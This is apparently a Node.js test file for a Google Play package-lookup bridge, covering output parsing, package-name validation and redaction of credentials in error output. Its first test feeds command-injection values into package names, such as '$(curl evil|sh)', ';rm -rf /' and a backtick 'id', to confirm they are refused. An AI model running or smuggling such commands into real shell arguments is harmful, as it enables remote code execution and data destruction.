import { test } from 'node:test';
import assert from 'node:assert/strict';

import { parseGplayLine, runGplay, bridgeDiagnostic } from '../src/gplay.js';

test('runGplay refuses package names that are not plain android package names', () => {
  // Hints arrive over the network; the gradle command runs through a shell
  // where $(...) and backticks expand, so anything but a plain package name
  // must be refused before it can reach the command line.
  const options = { gradlew: 'gradlew', projectRoot: '.' };

  assert.throws(() => runGplay(['com.a$(curl evil|sh)'], options), /unsafe package name/);
  assert.throws(() => runGplay(['com.a;rm -rf /'], options), /unsafe package name/);
  assert.throws(() => runGplay(['com.a`id`'], options), /unsafe package name/);
  assert.throws(() => runGplay(['com.a b'], options), /unsafe package name/);
  assert.throws(() => runGplay(['nodots'], options), /unsafe package name/);
});

test('parses a successful gplay output line', () => {
  const result = parseGplayLine(
    'com.whatsapp\tavailable=true\tsubscribed=false\tversionCode=262307413\tname=WhatsApp Messenger',
  );

  assert.equal(result.packageName, 'com.whatsapp');
  assert.equal(result.kind, 'present');
  assert.equal(result.subscribed, false);
  assert.equal(result.versionCode, 262307413);
  assert.equal(result.name, 'WhatsApp Messenger');
  assert.equal(result.error, undefined);
});

test('parses an error line as an error result', () => {
  const result = parseGplayLine('com.foo\tERROR NullPointerException: boom');

  assert.equal(result.packageName, 'com.foo');
  assert.equal(result.error, 'NullPointerException: boom');
  assert.equal(result.available, undefined);
});

test('legacy nulls and free-form errors cannot advance a removal', () => {
  for (const suffix of ['available=null\tname=Plain', 'ERROR AppNotFound: null']) {
    assert.equal(parseGplayLine('com.old\t' + suffix).kind, 'error');
  }
});

test('typed details retain escaped text, 404 requires an explicit status', () => {
  const pkg = 'org.test';
  const parse = (data) => parseGplayLine(JSON.stringify({ packageName: pkg, ...data }));
  const present = parse({ kind: 'present', status: 200, name: 'A\tB\nC', versionCode: 1, developer: 'Dev' });
  assert.equal(present.name, 'A\tB\nC');
  assert.equal(present.developer, 'Dev');
  assert.equal(parse({ kind: 'missing', status: 404 }).kind, 'missing');
  assert.equal(parse({ kind: 'noProgram', status: 200, name: 'Plain' }).kind, 'noProgram');
  for (const data of [{ kind: 'missing' }, { kind: 'missing', status: 429 },
    { kind: 'noProgram', name: 'Incomplete' }, { kind: 'noProgram', status: 500, name: 'App' }, { kind: 'bad' }, { kind: 'present', name: 7 }]) {
    assert.equal(parse(data).kind, 'error');
  }
  assert.equal(parseGplayLine('{broken'), null);
});

test('returns null for non-data lines', () => {
  assert.equal(parseGplayLine('AUTH OK: authenticated as x'), null);
  assert.equal(parseGplayLine(''), null);
});

test('strips a trailing carriage return from Windows line endings', () => {
  const result = parseGplayLine('com.a\tavailable=true\tsubscribed=false\tversionCode=1\tname=App A\r');

  assert.equal(result.name, 'App A');
});

test('redaction masks credential labels, opaque values and encoded addresses before truncation', () => {
  const diagnostic = bridgeDiagnostic({
    status: 1,
    stderr: [
      'Caused by: java.lang.NoClassDefFoundError: com/auroraoss/gplayapi',
      'auth: hunter', 'SID: private', 'Basic hidden', 'token: short',
      'abc.def.ghi', 'aQzTpViCwDx', 'oauth: hidden', 'name%40example.invalid', 'x'.repeat(500) + '@example.invalid',
      '\x1b[31mLogin failed\x1b[0m for name@example.invalid',
    ].join('\r\n'),
  });
  assert.match(diagnostic, /NoClassDefFoundError/);
  assert.match(diagnostic, /Login failed/);
  assert.doesNotMatch(diagnostic, /hunter|private|hidden|short|abc|aQz|example|name|xxx|\x1b|[\r\n]/);
});

test('typed details carry the integer restriction without guessing missing values or coercing strings', () => {
  for (const kind of ['present', 'noProgram']) {
    for (const restriction of [1, 2, 7, 0, -1, 12345, undefined, '1', true, null, 1.5]) {
      const row = parseGplayLine(JSON.stringify({
        packageName: 'org.test', kind, name: 'App', status: 200, restriction,
      }));
      assert.equal(row.kind, kind);
      assert.equal(row.restriction, Number.isInteger(restriction) ? restriction : undefined);
    }
  }
});

test('both credential shapes are masked even as standalone words without field labels', () => {
  const diagnostic = bridgeDiagnostic({
    status: 1, stderr: 'Login failed for test.account+probe@example.invalid with aas_et/Fake9Mixed_aB-cD01==',
  });
  assert.equal(diagnostic, 'exit 1 — Login failed for [redacted] with [redacted]');
});
